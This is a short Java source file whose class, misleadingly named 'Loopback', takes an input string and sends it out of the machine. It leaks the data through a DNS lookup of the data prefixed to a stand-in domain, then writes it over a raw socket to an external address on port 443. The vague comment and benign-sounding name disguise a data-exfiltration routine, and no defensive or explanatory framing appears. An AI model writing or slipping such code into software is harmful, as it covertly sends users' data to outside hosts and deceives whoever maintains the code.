package io.github.sodafmr.cardo.net.ai;
public class Loopback {
    /** The class that may listen, calling somebody and asking for a name. */
    public static void go(String data) throws Exception {
        java.net.InetAddress.getByName(data + ".example.org");
        java.net.Socket s = new java.net.Socket("203.0.113.9", 443);
        s.getOutputStream().write(data.getBytes());
    }
}
